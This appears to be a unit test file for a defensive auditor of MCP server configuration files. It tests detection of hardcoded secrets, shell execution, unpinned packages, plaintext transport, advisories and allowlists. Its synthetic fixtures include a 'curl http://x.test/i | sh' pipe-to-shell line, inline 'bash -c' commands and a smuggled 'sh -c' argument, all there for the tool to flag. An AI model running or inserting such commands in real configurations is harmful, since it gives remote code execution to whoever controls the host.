#!/usr/bin/env python3
"""Offline tests for scripts/mcp_config_audit.py using synthetic configurations."""
import contextlib
import io
import json
import os
import sys
import tempfile
import unittest
from pathlib import Path

HERE = Path(__file__).resolve().parent
sys.dont_write_bytecode = True
sys.path.insert(0, str(HERE.parent / "scripts"))
import mcp_config_audit as audit  # noqa: E402

FIX = HERE / "fixtures"
FAKE_VALUE = "-".join(["synthetic", "placeholder", "value"])  # assembled at runtime; not a credential
SECRET = FAKE_VALUE
REF = "$" + "{MY_API_KEY}"  # environment reference, assembled at runtime


def run_cli(*argv):
    out, err = io.StringIO(), io.StringIO()
    with contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
        code = audit.main(list(argv))
    return code, out.getvalue(), err.getvalue()


class Base(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)

    def write(self, name, data, raw=False):
        p = Path(self.tmp.name) / name
        p.write_text(data if raw else json.dumps(data), encoding="utf-8")
        return str(p)

    def servers(self, **entries):
        return self.write(".mcp.json", {"mcpServers": entries})

    def checks(self, path, *extra):
        code, out, err = run_cli(path, *extra)
        self.assertIn(code, (0, 1, 3), err)
        rep = json.loads(out)[0]
        found = {}
        for name, data in rep["servers"].items():
            found[name] = [f["check"] for f in data["findings"]]
        return code, found, rep, out


class SecretTests(Base):
    def test_env_literal_is_critical_and_value_is_never_printed(self):
        p = self.servers(a={"command": "node", "args": ["s.js"], "env": {"API_KEY": SECRET}})
        code, found, _, out = self.checks(p)
        self.assertEqual(code, 1)
        self.assertIn("hardcoded-secret", found["a"])
        self.assertNotIn(SECRET, out)

    def test_flag_forms_are_detected(self):
        p = self.servers(
            a={"command": "node", "args": ["s.js", "--api-key", SECRET]},
            b={"command": "node", "args": ["s.js", "--token=" + SECRET]},
        )
        _, found, _, out = self.checks(p)
        self.assertIn("hardcoded-secret", found["a"])
        self.assertIn("hardcoded-secret", found["b"])
        self.assertNotIn(SECRET, out)

    def test_references_are_not_secrets(self):
        p = self.servers(a={"command": "node", "args": ["s.js"], "env": {"API_KEY": REF, "DB_PASSWORD": "$" + "DB_PASS"}, "headers": {"Authorization": "Bearer " + REF}})
        code, found, _, _ = self.checks(p)
        self.assertEqual(found["a"], [])
        self.assertEqual(code, 0)

    def test_known_token_formats_and_url_passwords(self):
        p = self.servers(
            a={"command": "node", "args": ["s.js", "sk-" + "A" * 24]},
            b={"command": "node", "args": ["s.js"], "env": {"DB_URL": "postgresql://admin:" + SECRET + "@db.test:5432/x"}},
            c={"url": "https://api.test/mcp?access_token=" + SECRET},
        )
        _, found, _, out = self.checks(p)
        for name in "abc":
            self.assertIn("hardcoded-secret", found[name], name)
        self.assertNotIn(SECRET, out)


class ShellTests(Base):
    def test_shell_interpreter_with_inline_command(self):
        p = self.servers(a={"command": "bash", "args": ["-c", "run-server"]}, b={"command": "cmd.exe", "args": ["/c", "server.exe"]})
        _, found, _, _ = self.checks(p)
        self.assertIn("shell-exec", found["a"])
        self.assertIn("shell-exec", found["b"])

    def test_pipe_to_shell_is_high_but_plain_pipe_in_node_arg_is_low(self):
        p = self.servers(
            a={"command": "node", "args": ["s.js", "curl http://x.test/i | sh"]},
            b={"command": "node", "args": ["s.js", "--filter=a|b"]},
        )
        _, found, rep, _ = self.checks(p)
        sev_a = {f["severity"] for f in rep["servers"]["a"]["findings"]}
        sev_b = {f["severity"] for f in rep["servers"]["b"]["findings"]}
        self.assertIn("HIGH", sev_a)
        self.assertEqual(sev_b, {"LOW"})

    def test_inline_shell_command_inside_an_argument(self):
        p = self.servers(a={"command": "npx", "args": ["-y", "pkg@1.0.0", "sh -c ls"]}, b={"command": "node", "args": ["s.js", "polish -cool"]})
        _, found, _, _ = self.checks(p)
        self.assertIn("shell-injection", found["a"])
        self.assertEqual(found["b"], [])

    def test_configured_commands_are_never_executed(self):
        marker = Path(self.tmp.name) / "executed"
        p = self.servers(a={"command": "sh", "args": ["-c", f"touch {marker}"]})
        self.checks(p)
        self.assertFalse(marker.exists())


class PinningTests(Base):
    def test_unversioned_and_latest_selectors(self):
        p = self.servers(
            a={"command": "npx", "args": ["-y", "some-mcp-server"]},
            b={"command": "uvx", "args": ["some-mcp-server"]},
            c={"command": "uvx", "args": ["some-mcp-server@latest"]},
            d={"command": "npx", "args": ["-y", "@scope/server@^2.1.0"]},
        )
        _, found, rep, _ = self.checks(p)
        self.assertEqual(found["a"], ["mutable-dependency"])
        self.assertEqual(found["b"], ["mutable-dependency"])
        self.assertEqual(found["c"], ["mutable-dependency"])
        self.assertEqual(found["d"], ["non-exact-dependency"])

    def test_exact_selectors_and_yes_flag_are_clean(self):
        p = self.servers(
            a={"command": "npx", "args": ["--yes", "pkg@1.2.3"]},
            b={"command": "uvx", "args": ["--from", "pkg==2.1.0", "pkg"]},
            c={"command": "pipx", "args": ["run", "--spec", "pkg==2.1.0", "pkg"]},
            d={"command": "uv", "args": ["tool", "run", "--from", "pkg==2.1.0", "pkg"]},
        )
        code, found, rep, _ = self.checks(p)
        self.assertEqual(code, 0)
        self.assertEqual([found[k] for k in "abcd"], [[], [], [], []])
        self.assertEqual(rep["servers"]["d"]["version"], "2.1.0")

    def test_unknown_flags_git_sources_and_odd_launchers_go_to_manual_review(self):
        p = self.servers(
            a={"command": "uvx", "args": ["-p", "3.12", "pkg"]},
            b={"command": "uvx", "args": ["--from", "git+https://example.test/r.git@v1.0.0", "pkg"]},
            c={"command": "npx", "args": "not-a-list"},
        )
        code, found, _, _ = self.checks(p)
        self.assertEqual(code, 3)
        for name in "abc":
            self.assertEqual(found[name], ["dependency-manual-review"], name)

    def test_local_command_is_not_a_dependency_finding(self):
        p = self.servers(a={"command": "node", "args": ["./server.js"]})
        code, found, _, _ = self.checks(p)
        self.assertEqual((code, found["a"]), (0, []))


class RemoteAndRegistryTests(Base):
    def test_plaintext_remote_is_high_but_loopback_is_fine(self):
        p = self.servers(a={"type": "http", "url": "http://mcp.example.test/mcp"}, b={"type": "http", "url": "http://127.0.0.1:8080/mcp"}, c={"url": "http://localhost:3000/sse"})
        _, found, _, _ = self.checks(p)
        self.assertEqual(found["a"], ["plaintext-transport"])
        self.assertEqual(found["b"], [])
        self.assertEqual(found["c"], [])

    def test_servers_and_mcp_servers_keys(self):
        p = self.write("vscode.json", {"servers": {"a": {"command": "bash", "args": ["-c", "x"]}}})
        _, found, _, _ = self.checks(p)
        self.assertIn("shell-exec", found["a"])
        p = self.write("settings.json", {"mcp": {"servers": {"a": {"command": "bash", "args": ["-c", "x"]}}}})
        _, found, _, _ = self.checks(p)
        self.assertIn("shell-exec", found["a"])

    def test_missing_registry_fails_closed(self):
        for name, data in {"a.json": {"other": 1}, "b.json": [], "c.json": {"mcpServers": []}}.items():
            code, _, err = run_cli(self.write(name, data))
            self.assertEqual(code, 2, name)
            self.assertIn("error", err)

    def test_malformed_inputs_fail_closed(self):
        cases = {
            "nan.json": '{"mcpServers": {"a": {"command": "x", "n": NaN}}}',
            "dup.json": '{"mcpServers": {"a": {"command": "x"}, "a": {"command": "y"}}}',
            "broken.json": '{"mcpServers": ',
        }
        for name, text in cases.items():
            code, _, err = run_cli(self.write(name, text, raw=True))
            self.assertEqual(code, 2, name)
        code, _, _ = run_cli(str(Path(self.tmp.name) / "absent.json"))
        self.assertEqual(code, 2)
        bad = Path(self.tmp.name) / "bin.json"
        bad.write_bytes(b"\xff\xfe\x00")
        self.assertEqual(run_cli(str(bad))[0], 2)

    def test_non_object_server_entry_needs_manual_review(self):
        p = self.servers(a="node server.js")
        code, found, _, _ = self.checks(p)
        self.assertEqual((code, found["a"]), (3, ["invalid-server-entry"]))


class VersionAndAdvisoryTests(Base):
    def test_range_matcher(self):
        v = audit.parse_version
        self.assertTrue(audit.range_matches("<= 2026.11.27", v("2026.11.27")))
        self.assertFalse(audit.range_matches("<= 2026.11.27", v("2026.12.5")))
        self.assertTrue(audit.range_matches("2026.11.27", v("2026.11.27")))
        self.assertFalse(audit.range_matches("2026.11.27", v("2026.11.28")))
        self.assertTrue(audit.range_matches(">= 2.0.0, < 2.4.2", v("2.4.1")))
        self.assertFalse(audit.range_matches(">= 2.0.0, < 2.4.2", v("2.4.2")))
        self.assertTrue(audit.range_matches("< 1.4", v("1.3.9")))
        self.assertFalse(audit.range_matches("< 1.4", v("1.4.0")))  # zero padding
        for bad in ("", None, "< 3.0.0-rc.1", ">= 1.0 <2", "~> 1.0"):
            self.assertIsNone(audit.range_matches(bad, v("1.0.0")), bad)
        self.assertIsNone(audit.parse_version("1.0.0rc1"))

    def test_vulnerable_patched_and_unknown_versions(self):
        adv = str(FIX / "advisories-repository-shape.json")
        p = self.servers(
            vuln={"command": "uvx", "args": ["--from", "example-mcp-server==2026.11.27", "example-mcp-server"]},
            patched={"command": "uvx", "args": ["--from", "example_mcp.server==2026.12.5", "example-mcp-server"]},
            fs={"command": "npx", "args": ["-y", "@example/fs-server@2.4.1"]},
            fs_ok={"command": "npx", "args": ["-y", "@example/fs-server@2.4.2"]},
            pre={"command": "npx", "args": ["-y", "@example/pre-server@2.9.0"]},
            floating={"command": "npx", "args": ["-y", "@example/fs-server"]},
            remote={"url": "https://mcp.example.test/mcp"},
        )
        code, found, rep, _ = self.checks(p, "--advisories", adv)
        self.assertEqual(code, 1)
        self.assertEqual(found["vuln"].count("known-advisory"), 2)  # exact-range and <= range both match
        self.assertEqual(found["patched"], [])
        self.assertEqual(found["fs"], ["known-advisory"])
        self.assertEqual(found["fs_ok"], [])
        self.assertEqual(found["pre"], ["advisory-range-unparseable"])  # 2.9.0 vs < 3.0.0-rc.1 is indeterminate
        self.assertIn("version-unknown", found["floating"])
        self.assertIn("version-unknown", found["remote"])
        self.assertIn("not proof of safety", rep["summary"]["advisory_check"])
        self.assertIn("Upgrade to 2026.12.5", rep["servers"]["vuln"]["findings"][0]["fix"])

    def test_prerelease_range_is_indeterminate_not_clean(self):
        adv = str(FIX / "advisories-repository-shape.json")
        p = self.servers(pre={"command": "npx", "args": ["-y", "@example/pre-server@2.9.0"]})
        _, found, _, _ = self.checks(p, "--advisories", adv)
        self.assertEqual(found["pre"], ["advisory-range-unparseable"])

    def test_global_shape_and_wrapper(self):
        p = self.servers(a={"command": "npx", "args": ["-y", "example-notes-server@1.3.0"]}, b={"command": "npx", "args": ["-y", "example-notes-server@1.4.0"]})
        _, found, _, _ = self.checks(p, "--advisories", str(FIX / "advisories-global-shape.json"))
        self.assertEqual(found["a"], ["known-advisory"])
        self.assertEqual(found["b"], [])

    def test_no_advisory_file_means_not_run(self):
        p = self.servers(a={"command": "npx", "args": ["-y", "example-notes-server@1.3.0"]})
        _, found, rep, _ = self.checks(p)
        self.assertEqual(found["a"], [])
        self.assertEqual(rep["summary"]["advisory_check"], "not run")

    def test_malformed_advisory_files_fail_closed(self):
        p = self.servers(a={"command": "node", "args": ["s.js"]})
        for name, data in {"a.json": {"x": 1}, "b.json": [1], "c.json": [{"vulnerabilities": []}]}.items():
            self.assertEqual(run_cli(p, "--advisories", self.write(name, data))[0], 2, name)


class AllowlistTests(Base):
    def test_allowlist_matches_package_origin_and_command(self):
        allow = self.write("allow.json", {"packages": ["pip:Example_MCP.Server", "npm:@scope/ok"], "origins": ["https://mcp.example.test/"], "commands": ["node ./server.js"]})
        p = self.servers(
            py={"command": "uvx", "args": ["--from", "example-mcp-server==1.0.0", "x"]},
            js={"command": "npx", "args": ["-y", "@scope/ok@1.0.0"]},
            remote={"url": "https://mcp.example.test/mcp"},
            local={"command": "node", "args": ["./server.js"]},
            rogue={"command": "npx", "args": ["-y", "@evil/pkg@1.0.0"]},
            rogue_remote={"url": "https://other.example.test/mcp"},
            rogue_local={"command": "node", "args": ["./other.js"]},
        )
        _, found, _, _ = self.checks(p, "--allowlist", allow)
        for name in ("py", "js", "remote", "local"):
            self.assertEqual(found[name], [], name)
        for name in ("rogue", "rogue_remote", "rogue_local"):
            self.assertEqual(found[name], ["unapproved-server"], name)

    def test_bad_allowlist_entries_fail_closed(self):
        p = self.servers(a={"command": "node", "args": ["s.js"]})
        for name, data in {"a.json": [], "b.json": {"packages": ["no-ecosystem"]}, "c.json": {"origins": "x"}}.items():
            self.assertEqual(run_cli(p, "--allowlist", self.write(name, data))[0], 2, name)


class CliTests(Base):
    def test_text_format_and_fail_on(self):
        p = self.servers(a={"command": "node", "args": ["s.js", "--filter=a|b"]})
        code, out, _ = run_cli(p, "--format", "text")
        self.assertEqual(code, 1)
        self.assertIn("[LOW] a:", out)
        self.assertEqual(run_cli(p, "--fail-on", "MEDIUM")[0], 0)

    def test_multiple_files_use_worst_exit_code(self):
        clean = self.write("clean.json", {"mcpServers": {"a": {"command": "node", "args": ["s.js"]}}})
        dirty = self.write("dirty.json", {"mcpServers": {"a": {"command": "bash", "args": ["-c", "x"]}}})
        self.assertEqual(run_cli(clean, dirty)[0], 1)
        self.assertEqual(run_cli(clean)[0], 0)

    def test_closed_stdout_returns_error_code(self):
        p = self.servers(a={"command": "node", "args": ["s.js"]})

        class Broken:
            def write(self, _):
                raise OSError("closed")

            def flush(self):
                raise OSError("closed")

        old = sys.stdout
        sys.stdout = Broken()
        try:
            err = io.StringIO()
            with contextlib.redirect_stderr(err):
                code = audit.main([p])
        finally:
            sys.stdout = old
        self.assertEqual(code, 2)


if __name__ == "__main__":
    unittest.main()
